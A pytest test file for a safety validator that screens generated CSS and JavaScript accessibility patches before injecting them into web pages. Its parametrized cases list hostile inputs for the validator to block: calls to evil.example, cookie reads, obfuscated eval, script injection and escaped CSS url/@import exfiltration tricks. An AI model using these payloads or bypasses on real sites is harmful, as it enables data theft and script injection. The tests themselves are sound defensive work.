from __future__ import annotations

import asyncio
import sys
from pathlib import Path

import pytest
from playwright.async_api import async_playwright

BACKEND_DIR = Path(__file__).resolve().parents[1]
if str(BACKEND_DIR) not in sys.path:
    sys.path.insert(0, str(BACKEND_DIR))

from app.drivers.playwright_cdp import PlaywrightCDPSession
from app.patch_safety import validate_patch_safety


def test_validate_patch_safety_allows_clean_a11y_patch():
    css = """
    button:focus-visible { outline: 3px solid #2563eb !important; }
    .day-cell { min-width: 32px; min-height: 32px; }
    """
    js = """
    // Only clean DOM APIs here
    document.querySelectorAll('.pay-btn').forEach(el => {
      if (!el.dataset.wfBound) {
        el.dataset.wfBound = '1';
        el.setAttribute('role', 'button');
        el.setAttribute('tabindex', '0');
      }
    });
    """
    ok, violations, _, _ = validate_patch_safety(css, js)
    assert ok is True, violations
    assert violations == []


@pytest.mark.parametrize(
    "css,js",
    [
        ("button { outline: 3px solid blue;", ""),  # unbalanced braces
        ("body { display: none; }", ""),
        ("html { visibility: hidden; }", ""),
        ("* { opacity: 0; }", ""),
        ("a { color: red; } </style><script>alert(1)</script>", ""),
        ("a { background: url(javascript:alert(1)); }", ""),
        ("", "document.write('x');"),
        ("", "window.location.href = 'https://evil.example';"),
        ("", "fetch('https://evil.example/steal');"),
        ("", "eval('1+1');"),
        ("", "new Function('return 1')();"),
        ("", "document.body.innerHTML = 'wiped';"),
        ("", "console.log(document.cookie);"),
        ("", "window.open('https://spam.example');"),
    ],
)
def test_validate_patch_safety_blocks_dangerous_patterns(css: str, js: str):
    ok, violations, _, _ = validate_patch_safety(css, js)
    assert ok is False, f"Expected block for css={css!r} js={js!r}"
    assert len(violations) >= 1


@pytest.mark.asyncio
async def test_inject_patch_safe_and_mutation_observer_reapplies():
    html = """<!doctype html><html lang="en"><head><title>T</title></head><body>
      <main><h1>Shop</h1><div class="pay-btn" id="p1">Order</div></main>
    </body></html>"""
    css = ".pay-btn:focus-visible { outline: 3px solid #10b981; }"
    js = """
    document.querySelectorAll('.pay-btn').forEach(el => {
      if (!el.dataset.wfBound) {
        el.dataset.wfBound = '1';
        el.setAttribute('role', 'button');
        el.setAttribute('tabindex', '0');
      }
    });
    """
    async with async_playwright() as p:
        b = await p.chromium.launch(headless=True, args=["--no-sandbox", "--disable-dev-shm-usage"])
        ctx = await b.new_context(viewport={"width": 1280, "height": 800})
        page = await ctx.new_page()
        await page.set_content(html)
        sess = PlaywrightCDPSession(ctx, page)

        ok, notes, _ = await sess.inject_patch(css, js)
        assert ok is True, notes
        assert await page.get_attribute("#p1", "role") == "button"

        # Dynamically append a new node and confirm throttled MutationObserver heals it too!
        await page.evaluate("""() => {
          const d = document.createElement('div');
          d.className = 'pay-btn';
          d.id = 'p2';
          d.textContent = 'Order 2';
          document.querySelector('main').appendChild(d);
        }""")
        await page.wait_for_timeout(320)
        assert await page.get_attribute("#p2", "role") == "button"
        assert await page.get_attribute("#p2", "tabindex") == "0"

        await ctx.close()
        await b.close()


@pytest.mark.asyncio
@pytest.mark.parametrize("when", ["at once", "later"])
async def test_a_patch_with_an_endless_loop_cannot_freeze_the_session(when: str, monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setattr("app.drivers.playwright_cdp.PAGE_SCRIPT_LIMIT_S", 1.5)
    loop = "for (;;) { document.title = 'busy'; }"
    js = loop if when == "at once" else f"setTimeout(() => {{ {loop} }}, 20);"
    async with async_playwright() as p:
        b = await p.chromium.launch(headless=True, args=["--no-sandbox", "--disable-dev-shm-usage"])
        ctx = await b.new_context()
        page = await ctx.new_page()
        await page.set_content("<!doctype html><html lang='en'><title>T</title><main><h1>Shop</h1><button>Order</button></main></html>")
        sess = PlaywrightCDPSession(ctx, page)
        ok, notes, _ = await sess.inject_patch("h1 { color: #111; }", js)
        probe = await asyncio.wait_for(sess.probe_dom(), 15)
        await b.close()
    assert ok is (when == "later")
    assert ok or "did not end" in notes
    assert "Order" in probe.aria_snapshot


@pytest.mark.asyncio
async def test_inject_patch_blocks_unsafe_before_browser_and_rolls_back_regression():
    html = """<!doctype html><html lang="en"><head><title>T</title></head><body>
      <main><h1>Checkout</h1><p>This is a visible page with plenty of helpful checkout copy for customers.</p>
      <button id="b1">Pay</button><button id="b2">Cancel</button></main>
    </body></html>"""
    async with async_playwright() as p:
        b = await p.chromium.launch(headless=True, args=["--no-sandbox", "--disable-dev-shm-usage"])
        ctx = await b.new_context(viewport={"width": 1280, "height": 800})
        page = await ctx.new_page()
        await page.set_content(html)
        sess = PlaywrightCDPSession(ctx, page)

        # 1. Static guard rejects network call before entering page
        ok1, notes1, _ = await sess.inject_patch("", "fetch('https://evil.example');")
        assert ok1 is False and "safety guard" in notes1.lower()
        assert await page.locator("#wf-live-patch-style").count() == 0

        # 2. Runtime regression guard rolls back a JS patch that hides body
        ok2, notes2, _ = await sess.inject_patch(".x { color: red; }", "document.body.style.display = 'none';")
        assert ok2 is False and "rolled back" in notes2.lower() and "body became hidden" in notes2.lower()
        assert await page.locator("#wf-live-patch-style").count() == 0
        assert await page.evaluate("() => window.__wfPatchActive") is False

        # 3. Runtime error guard rolls back cleanly on thrown exception
        ok3, notes3, _ = await sess.inject_patch(".x { color: red; }", "nonExistentFnCall();")
        assert ok3 is False and "rolled back" in notes3.lower()
        assert await page.locator("#wf-live-patch-style").count() == 0

        await ctx.close()
        await b.close()


@pytest.mark.asyncio
async def test_inject_patch_mutation_observer_is_capped_and_throttled():
    html = """<!doctype html><html lang="en"><head><title>T</title></head><body>
      <main><h1>SPA</h1><div id="mount"></div><button id="ok">Go</button></main>
    </body></html>"""
    # Intentionally mutates DOM on every run to verify observer pauses/throttles/caps cleanly
    js = """
    const m = document.getElementById('mount');
    if (m) {
      const span = document.createElement('span');
      span.textContent = 'x';
      m.appendChild(span);
    }
    """
    async with async_playwright() as p:
        b = await p.chromium.launch(headless=True, args=["--no-sandbox", "--disable-dev-shm-usage"])
        ctx = await b.new_context(viewport={"width": 1280, "height": 800})
        page = await ctx.new_page()
        await page.set_content(html)
        sess = PlaywrightCDPSession(ctx, page)
        ok, _, _ = await sess.inject_patch("", js)
        assert ok is True
        await page.wait_for_timeout(450)
        count = await page.evaluate("() => window.__wfPatchApplyCount")
        assert 1 <= count <= 5, f"Expected throttled apply count (1..5), got {count}"
        await ctx.close()
        await b.close()


@pytest.mark.asyncio
async def test_tab_heal_sanitizes_unsafe_css_and_on_attr():
    import json
    from types import SimpleNamespace
    from app.engines.direct_gemini import DirectGeminiEngine
    from app.models import TabHealRequest

    engine = DirectGeminiEngine(api_key="dummy-test-key")

    class _FakeModels:
        async def generate_content(self, **kwargs):
            payload = {
                "summary": "Patched tab",
                "css_patch": "body { display: none; }",
                "dom_fixes": [
                    {"selector": "#btn", "action": "set_attr", "attr": "onclick", "value": "alert(1)"},
                    {"selector": "#btn", "action": "add_aria_label", "label": "Submit order"},
                ],
                "barriers": [],
            }
            return SimpleNamespace(text=json.dumps(payload))

    class _FakeClient:
        aio = SimpleNamespace(models=_FakeModels())

    engine._client = _FakeClient()
    res = await engine.synthesize_declarative_tab_patch(
        TabHealRequest(url="https://example.com", title="Test", issues=[], html_excerpt="<button id='btn'></button>")
    )
    assert res.css_patch == "", "Unsafe CSS must be stripped"
    assert "safety guard" in res.summary.lower()
    assert len(res.dom_fixes) == 1 and res.dom_fixes[0].action == "add_aria_label"


@pytest.mark.parametrize(
    "js",
    [
        'var a = "http://x"; fetch("/y")',
        'var a = "/*"; eval("1"); var b = "*/"',
        'window["fetch"]("/x")',
        'self["ev" + "al"]("1")',
        'const c = document["cookie"]',
        'new Image().title = "x"',
        'el.src = "https://evil.example/?" + name',
        'el.setAttribute("src", "https://evil.example/x.js")',
        'el.setAttribute("onclick", "x()")',
        'document.createElement("script")',
        'el.insertAdjacentHTML("beforeend", "<img>")',
        'top.location = "https://evil.example"',
        'location = "https://evil.example"',
        'import("https://evil.example/x.js")',
    ],
)
def test_safety_filter_blocks_bypass_tricks(js: str):
    assert validate_patch_safety("", js)[0] is False


@pytest.mark.parametrize(
    "css",
    [
        '@import "https://evil.example/x.css";',
        "a { background: url(//evil.example/x) }",
        'input[value^="a"] { background: image-set("https://evil.example/a" 1x) }',
        'a { background: url("\\68ttps://evil.example/x") }',
        "a { background: u\\72l(https://evil.example/x) }",
        '@\\69mport "https://evil.example/x.css";',
        "a { background: url(/logout) }",
        'a::after { content: "/*" } a { background: url(//evil.example/x) } b::after { content: "*/" }',
    ],
)
def test_safety_filter_blocks_external_css(css: str):
    assert validate_patch_safety(css, "")[0] is False


def test_safety_filter_allows_a_normal_accessibility_patch():
    css = '.free::after { content: "\\2713 free" } .menu:focus-within .panel { display: block } .chip { background: url("data:image/svg+xml,%3Csvg/%3E") }'
    js = """
    // Name the close button and support the keyboard
    const btn = document.querySelector("#close");
    if (btn && !btn.dataset.wfBound) {
      btn.dataset.wfBound = "1";
      btn.setAttribute("role", "button");
      btn.setAttribute("aria-label", "Close");
      btn.addEventListener("keydown", (e) => { if (e.key === "Enter") btn.click(); });
      const note = document.createElement("p");
      note.textContent = "Captions are not available for this media yet.";
      btn.parentElement.appendChild(note);
      if (location.hash === "#x") btn.focus();
    }
    """
    assert validate_patch_safety(css, js)[:2] == (True, [])
